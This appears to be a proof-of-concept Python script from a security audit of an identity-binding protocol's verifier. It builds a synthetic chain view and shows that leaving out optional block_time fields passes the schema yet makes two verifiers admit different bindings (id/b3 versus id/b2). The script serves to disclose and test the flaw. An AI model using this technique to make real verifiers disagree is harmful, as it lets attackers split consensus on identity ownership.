#!/usr/bin/env python3
"""PoC for F-15 (NEW-S3-05, Class I HIGH):
Omitting optional block_time at H_self (749550) and h_13 (749570) passes
conformance/schemas/chainview.schema.json with 0 errors — even while
block_times["749544"] >= opened_majority_unix proves calendar majority was
already reached at h_promo — and silently drops adult 0x13(B_2 -> B_3),
causing two-identity split-brain (ADMIT id/b3 vs ADMIT id/b2).

Root cause:
  tools/seallink_verifier.py:7323-7328
  maj_at_h = (opened_majority is not None and bt_h is not None and bt_h >= opened_majority)
             or (majority_cutoff_reached and H == eval_h)
  When block_time is omitted at H_self=749550 and h_13=749570, maj_at_h stays
  False until H == eval_h, keeping is_autonomous=False across h_13=749570 and
  silently discarding the adult's voluntary 0x13(B_2 -> B_3), before flipping
  capacity="autonomous" at H == eval_h.
  - Verifier A (negative control, includes block_times["749550", "749570"])
    -> ADMIT id/b3 (capacity="autonomous").
  - Verifier B (omits optional block_time at 749550, 749570; 0 schema errors)
    -> ADMIT id/b2 (capacity="autonomous").
"""
import copy
import hashlib
import json
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[5]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import jsonschema
from referencing import Registry, Resource

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def _h32(tag: str) -> str:
    return hashlib.sha256(f"f15:{tag}".encode()).hexdigest()


def _bh(h: int) -> str:
    return _h32(f"bh-{h}")


def _kp(tag: str) -> dict:
    sk = sl.deterministic_privkey(f"f15:{tag}")
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": pk33}
    p2wpkh_spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": xonly,
        "owner_pol": owner_pol,
        "p2wpkh_spk": p2wpkh_spk,
    }


def _make_chain(tip_h: int = 750000, now: int = 1800000000) -> dict:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("ftx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "inputs": [],
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 100000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def _clean(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _win(ch: dict, ptx=None, pv: int = 0, ki=None) -> dict:
    if ptx is None:
        ptx, ki = ch["_ftx"], ch["_fk"]
    pout = ch["txs"][ptx]["outputs"][str(pv)]
    return sv.make_segwit_input(
        ptx, pv, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=pout["script_pubkey_hex"]
    )


def _atx(ch: dict, txid: str, h: int, outs: dict, inputs=None, opret=None, version: int = 2) -> None:
    o = copy.deepcopy(outs)
    if opret is not None:
        o["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
    ch["txs"][txid] = {
        "confirmed_height": h,
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "inputs": inputs or [_win(ch)],
        "outputs": o,
        "version": version,
    }


def _an(ch: dict, name: str, reg: dict, opol: dict, vdict: dict, fh: int = 748000, uh: int = 748100, extra=None) -> dict:
    rec = sv.make_name_history(name, reg, opol, vdict, first_height=fh, update_height=uh, extra_updates=extra)
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec
    return rec


def _chainview_validator() -> jsonschema.Draft202012Validator:
    resources = []
    for p in list((REPO_ROOT / "schemas").glob("*.json")) + list((REPO_ROOT / "conformance" / "schemas").glob("*.json")):
        doc = json.loads(p.read_text(encoding="utf-8"))
        if "$id" in doc:
            resources.append((doc["$id"], Resource.from_contents(doc)))
    registry = Registry().with_resources(resources)
    cv_schema = json.loads((REPO_ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    return jsonschema.Draft202012Validator(cv_schema, registry=registry)


def main() -> None:
    ki_o, ki_cred = _kp("oi"), _kp("oc")
    kd, ka, kc, kg1_o, kb1, kb2, kb3, k_bs, k_ss = [
        _kp(x) for x in ("d", "a", "c", "g1", "b1", "b2", "b3", "bs", "ss")
    ]
    iss_reg = {"txid": _h32("oifu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_rpin = {
        "name": "id/reg",
        "owner_policy": ki_o["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]},
    }
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": {"txid": _h32("g1fu"), "vout": 0}}
    b1_reg = {"txid": _h32("b1fu"), "vout": 0}
    b2_reg = {"txid": _h32("b2fu"), "vout": 0}
    b3_reg = {"txid": _h32("b3fu"), "vout": 0}

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk, vac_ws = sl.compile_script_policy(vac_pol)
    vac_spk_h = vac_spk.hex()

    ch = _make_chain(tip_h=750000, now=1800000000)
    maj_unix = ch["block_times"]["749500"]  # Calendar majority reached at h=749500
    maj_salt = _h32("ms")

    _an(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}})
    bs, ss, ros, vac, rs = [_h32(x) for x in ("bs", "ss", "ros", "vac", "rs")]
    for tid, spk in [
        (bs, k_bs["p2wpkh_spk"]),
        (ss, k_ss["p2wpkh_spk"]),
        (ros, vac_spk_h),
        (vac, vac_spk_h),
        (rs, vac_spk_h),
    ]:
        _atx(ch, tid, 748200, {"0": {"script_pubkey_hex": spk, "value_sat": 1000}})

    q1 = {"den": 1, "min": 1, "num": 1}
    op = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs, "vout": 0},
        "claims": {
            "intended_name": "id/b1",
            "intended_owner_policy": kb1["owner_pol"],
            "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_unix}),
        },
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q1, "custody_change": q1, "effect_grant": q1, "routine_read": q1},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros, "vout": 0},
            "slots": [
                {
                    "initial_guardian_commitment": sl.clause_commit(_h32("d1"), g1_pin),
                    "slot": 1,
                    "vacant_utxo": {"txid": vac, "vout": 0},
                }
            ],
        },
        "issuer": iss_rpin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rs, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    oenv = sl.sign_envelope(op, [ki_cred["sk"]])
    oid = sl.object_id(op)
    oatx = _h32("atx")
    _atx(ch, oatx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(oenv)).hex())

    b1 = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1)
    btx = _h32("btx")
    ch["txs"][bs]["outputs"]["0"]["spent_by_txid"] = btx
    _atx(
        ch,
        btx,
        748500,
        {},
        inputs=[_win(ch, bs, 0, k_bs)],
        opret=sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )
    _an(ch, "id/b1", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, fh=748400, uh=748600)

    # 0x0c opens at 749400 -> promotes B_2 at h_promo=749544 (AFTER maj_unix=bt[749500]);
    # B_2 emancipating self-update at H_self=749550.
    b2 = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2)
    rtx = _h32("rtx")
    ch["txs"][rs]["outputs"]["0"]["spent_by_txid"] = rtx
    _atx(
        ch,
        rtx,
        749400,
        {"1": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}},
        inputs=[{"prev_txid": rs, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opret=sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=b2_reg["txid"], reg_vout=0).hex(),
    )

    # Adult voluntarily rebinds B_2 -> B_3 via 0x13 at h_13=749570 (D=144 -> promotes at 749714, Step-3 at 749720).
    off3 = _h32("off3")
    tx13_3 = _h32("tx13-3")
    b3 = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": off3, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b3",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb3["owner_pol"],
        "registration": b3_reg,
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3)
    f13_3 = sl.encode_opreturn(0x13, b3_id, b2_reg_txid_hex=b3_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()

    _an(
        ch,
        "id/b2",
        b2_reg,
        kb2["owner_pol"],
        {"link": {"origin": oid}},
        fh=749350,
        uh=749550,
        extra=[{"txid": tx13_3, "confirmed_height": 749570, "value": {}, "opreturn_hex": f13_3}],
    )
    b3_rec = _an(
        ch,
        "id/b3",
        b3_reg,
        kb3["owner_pol"],
        {},
        fh=749500,
        uh=749520,
        extra=[
            {"txid": off3, "confirmed_height": 749560, "value": {}},
            {"txid": _h32("b3-s3"), "confirmed_height": 749720, "value": {"link": {"origin": oid}}},
        ],
    )
    _atx(ch, b3_rec["updates"][1]["txid"], 749520, {"0": {"script_pubkey_hex": kb3["p2wpkh_spk"], "value_sat": 1000}})
    _atx(
        ch,
        off3,
        749560,
        {"1": {"script_pubkey_hex": kb3["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_win(ch, b3_rec["updates"][1]["txid"], 0, kb3)],
        version=0x7100,
    )
    _atx(
        ch,
        tx13_3,
        749570,
        {},
        inputs=[_win(ch), _win(ch, off3, 1, kb3)],
        opret=f13_3,
        version=0x7100,
    )

    ob = {
        "majority_salt_hex": maj_salt,
        "name_binding": b1,
        "name_binding_txid": btx,
        "opened_majority_unix": maj_unix,
        "origin": oenv,
        "origin_anchor_txid": oatx,
        "recovery_bindings": [b2],
        "voluntary_rebind_bindings": [b3],
    }
    v = sv.Tier1Verifier(
        operator_min_depth=6,
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    # NEGATIVE CONTROL — Verifier A includes block_times["749550"] and block_times["749570"] -> ADMIT id/b3
    st_a, err_a = v.verify_origin_and_status(ob, _clean(ch))
    print(f"NEG_CTRL Verifier A (with block_time@749550,749570): err={err_a}, active={st_a['binding']['name']}, cap={st_a['capacity']}")
    assert err_a is None and st_a["binding"]["name"] == "id/b3" and st_a["capacity"] == "autonomous"

    # EXPLOIT — Verifier B omits optional block_time at H_self=749550 and h_13=749570,
    # while KEEPING block_times["749544"] >= maj_unix (0 schema errors) -> ADMIT id/b2!
    ch_b = copy.deepcopy(ch)
    for h_rm in ("749550", "749570"):
        ch_b["block_times"].pop(h_rm, None)
    for u in ch_b["names"]["id/b2"]["updates"]:
        if u["confirmed_height"] in (749550, 749570):
            u.pop("block_time", None)
    ch_b["txs"][tx13_3].pop("block_time", None)

    cv_raw_b = {k: val for k, val in ch_b.items() if not k.startswith("_")}
    assert cv_raw_b["block_times"]["749544"] >= maj_unix

    cv_val = _chainview_validator()
    cv_errs = list(cv_val.iter_errors(cv_raw_b))
    print(f"Verifier B ChainView schema errors: {len(cv_errs)} (block_times[749544]={cv_raw_b['block_times']['749544']} >= maj_unix={maj_unix})")
    assert len(cv_errs) == 0, f"Unexpected ChainView schema errors: {cv_errs}"

    st_b, err_b = v.verify_origin_and_status(ob, sv.ChainView(cv_raw_b))
    print(f"EXPLOIT Verifier B (omits optional block_time@749550,749570): err={err_b}, active={st_b['binding']['name']}, cap={st_b['capacity']}")
    assert err_b is None and st_b["binding"]["name"] == "id/b2" and st_b["capacity"] == "autonomous"
    assert st_a["binding"]["name"] != st_b["binding"]["name"]

    print("PASS: poc_15_adult_rebind_blocktime_splitbrain")


if __name__ == "__main__":
    main()
